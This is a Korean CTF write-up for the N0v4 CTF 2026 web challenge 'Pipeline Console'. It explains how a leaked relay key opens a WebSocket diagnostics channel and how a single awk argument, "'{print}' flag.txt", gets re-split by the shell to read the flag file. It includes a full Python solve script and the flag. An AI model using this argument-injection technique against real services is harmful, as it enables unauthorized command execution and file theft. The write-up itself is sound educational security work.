---
{"title":"Pipeline Console","date":"2026-11-28","category":"ctf","section":["나이츠 프론티어에서 팀을 모아 온라인 CTF 참여하기"],"tags":["N0v4CTF 2026","나이츠 프론티어","web"],"summary":"N0v4 CTF 2026 web 문제 풀이."}
---

# Pipeline Console

[대회 후기](/posts/2026-11-29-knights-frontier-online-ctf.html)

## 요약

일반 계정에게 빌드 로그 화면이 제공하는 연결 정보에 진단 릴레이 키가 노출된다. 그 키로 WebSocket 진단 채널에 접속한 뒤, 허용된 `awk` 명령의 인수에 파일명을 끼워 넣어 `flag.txt`를 읽었다.

## 풀이 원리

일반 사용자는 `/pipeline/1`에서 빌드 로그를 볼 수 있다. 이 화면의 스크립트가 `/pipeline/1/connection-profile`을 호출한다. 실제 응답에는 `relay.path`가 `/pipeline/relay/ws`, `relay.header`가 `X-Relay-Key`, `relay.key`가 임시 접속 키로 들어 있었다. 따라서 로그만 보는 계정도 운영자용 릴레이에 필요한 연결 정보를 받는다.

릴레이에 `X-Relay-Key` 헤더를 붙여 접속하면 `Relay diagnostics connected.`가 돌아왔다. 진단 요청은 `{"type":"run","command":"pwd","args":[]}` 형태다. 이 정상 요청의 결과는 `/challenge`였다. `ls` 결과에는 `flag.txt`가 있었다. `cat`은 `Command is not allowed.`로 거절되지만 `awk`는 허용 목록에 있다.

`args`는 JSON 배열이지만, 서버가 각 인수를 안전하게 분리해 실행하지 않는다. 셸이 인수 내용의 공백과 따옴표를 다시 해석한다. `awk`의 인수 **하나**로 `"'{print}' flag.txt"`를 보내면, 셸에서 `awk '{print}' flag.txt`처럼 나뉜다. `{print}`는 파일의 각 줄을 그대로 출력하는 awk 프로그램이다. 실제 파일은 `flag.txt`였고 응답에 플래그가 나왔다.

## 풀이 코드

`requests`와 `websocket-client`가 필요하다. 새 문제 서비스 계정을 자동으로 만들어 재현한다.

### solve.py

```python
import json
import re
import secrets
import requests
import websocket

host = "harvard-neural-malpractice-comply.trycloudflare.com"
base = "https://" + host
s = requests.Session()
username = "solver_" + secrets.token_hex(6)
password = secrets.token_urlsafe(18)

r = s.post(base + "/register", data={"username": username, "password": password}, timeout=15)
r.raise_for_status()
cookie = s.cookies.get("pipeline_session")
if not cookie:
    raise RuntimeError("문제 서비스 등록 또는 로그인 실패")

r = s.get(base + "/pipeline/1/connection-profile", timeout=15)
r.raise_for_status()
relay = r.json()["relay"]
ws = websocket.create_connection(
    "wss://" + host + relay["path"],
    header=["Cookie: pipeline_session=" + cookie, relay["header"] + ": " + relay["key"]],
    origin=base,
    timeout=10,
)
try:
    ready = json.loads(ws.recv())
    if ready.get("type") != "ready":
        raise RuntimeError(ready)
    ws.send(json.dumps({"type": "run", "command": "awk", "args": ["'{print}' flag.txt"]}))
    result = json.loads(ws.recv())
    if result.get("type") != "completed":
        raise RuntimeError(result)
    flag = re.search(r"NVR\{[^}]+\}", result["output"])
    if not flag:
        raise RuntimeError(result)
    print(flag.group())
finally:
    ws.close()
```

## 결과

릴레이 출력: `NVR{c0ns0l3_n0_0n3_gu4rd3d}`. 플랫폼 제출 결과: `correct: true`.

## 플래그

```text
NVR{c0ns0l3_n0_0n3_gu4rd3d}
```
